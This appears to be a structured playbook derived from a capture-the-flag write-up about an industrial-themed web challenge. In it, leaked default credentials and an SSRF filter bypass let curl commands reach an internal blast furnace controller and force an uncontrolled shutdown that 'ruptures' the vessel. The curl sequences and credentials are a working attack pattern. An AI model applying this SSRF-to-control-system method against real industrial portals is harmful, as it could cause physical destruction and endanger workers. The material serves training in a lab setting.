# OT#003 — Blast Furnace Remote Operations Portal

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7B70DB948AF79FD4`
> Repository: DazBot13-boopt/ctf-writeups
> Original path: ot/ot003-furnace-portal.md
> Source: https://github.com/DazBot13-boopt/ctf-writeups/blob/71fa81a37e3725bc3e52100f0353e77d5884b185/ot/ot003-furnace-portal.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** Unknown
**Difficulty:** 

## Description

A blast furnace remote operations portal exposed to the corporate network. The furnace control system itself is never directly reachable — only this web portal is. The challenge involves: 1. Credential leakage via public files 2. SSRF filter bypass via case-sensitivity and IP encoding 3. Vessel rupture by triggering an uncontrolled shutdown

## Concept

The sensor integration endpoint (POST /ops/test-sensor) blocks private IPv4 ranges and hostname: Blocked patterns (case-sensitive): 127.* (localhost loopback) 10.* (private network) 172.* (private network) 192.168.* (private network) localhost (lowercase exact match) Bypass techniques:

## Objective

The public commissioning notes expose default operator credentials: These credentials are later used to authenticate SSRF requests.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Endpoint: GET `/commissioning-notes.txt
- Endpoint: GET `/status` (via SSRF)
- Endpoint: GET `/status` (via SSRF) (command 2)
- Endpoint: POST `/vent

## Tools

curl

## Phases

### analysis: Endpoint: GET `/commissioning-notes.txt`

The public commissioning notes expose default operator credentials: These credentials are later used to authenticate SSRF requests.

**Expected:** operator / St33lW0rks!2024

### analysis: Endpoint: GET `/status` (via SSRF)

Response: Critical parameters: temperature: 1550°C (high, approaching critical) pressure: 92 PSI (high) vented: false (pressure relief not activated) ruptured: false (vessel intact)

```bash
curl -H "X-Session-Id: " 'http://furnace:4000/status'
```

### analysis: Endpoint: GET `/status` (via SSRF) (command 2)

Response: Critical parameters: temperature: 1550°C (high, approaching critical) pressure: 92 PSI (high) vented: false (pressure relief not activated) ruptured: false (vessel intact)

Documented artifact:
{
  "temperature": 1550,
  "pressure": 92,
  "vented": false,
  "ruptured": false
}

### analysis: Endpoint: POST `/vent`

Safely vents pressure before emergency shutdown: Response: {"vented": true} Post-vent status:

```bash
curl -X POST -H "X-Session-Id: " 'http://furnace:4000/vent'
```

### analysis: Endpoint: POST `/vent` (command 2)

Safely vents pressure before emergency shutdown: Response: {"vented": true} Post-vent status:

Documented artifact:
{
  "temperature": 1550,
  "pressure": 35,      // ← pressure drops safely
  "vented": true,
  "ruptured": false
}

### analysis: Scenario A: Safe Shutdown (after venting)

Response: "Furnace stopped safely." Status: ruptured: false

```bash
curl -X POST -H "X-Session-Id: " 'http://furnace:4000/vent'
curl -X POST -H "X-Session-Id: " 'http://furnace:4000/emergency_stop'
```

### analysis: Scenario B: Uncontrolled Shutdown (without venting)

Response: "Uncontrolled shutdown with pressure still high: vessel ruptured." Status: ruptured: true ← Flag exposed Physics: Shutting down without venting causes the pressure system to fail catastrophically. The rupture event triggers access to the flag.

```bash
curl -X POST -H "X-Session-Id: " 'http://furnace:4000/emergency_stop'
```

### analysis: Endpoint: GET `/status` (after rupture)

Once the vessel is ruptured, the flag is included in the status response: Response (after rupture):

```bash
curl -H "X-Session-Id: " 'http://furnace:4000/status'
```

### analysis: Endpoint: GET `/status` (after rupture) (command 2)

Once the vessel is ruptured, the flag is included in the status response: Response (after rupture):

Documented artifact:
{
  "temperature": 1550,
  "pressure": 92,
  "vented": false,
  "ruptured": true,
  "flag": "<REDACTED_FLAG>"
}

## Source

- Repository: `DazBot13-boopt/ctf-writeups`
- Path: `ot/ot003-furnace-portal.md`
- Commit: `71fa81a37e3725bc3e52100f0353e77d5884b185`
- URL: https://github.com/DazBot13-boopt/ctf-writeups/blob/71fa81a37e3725bc3e52100f0353e77d5884b185/ot/ot003-furnace-portal.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
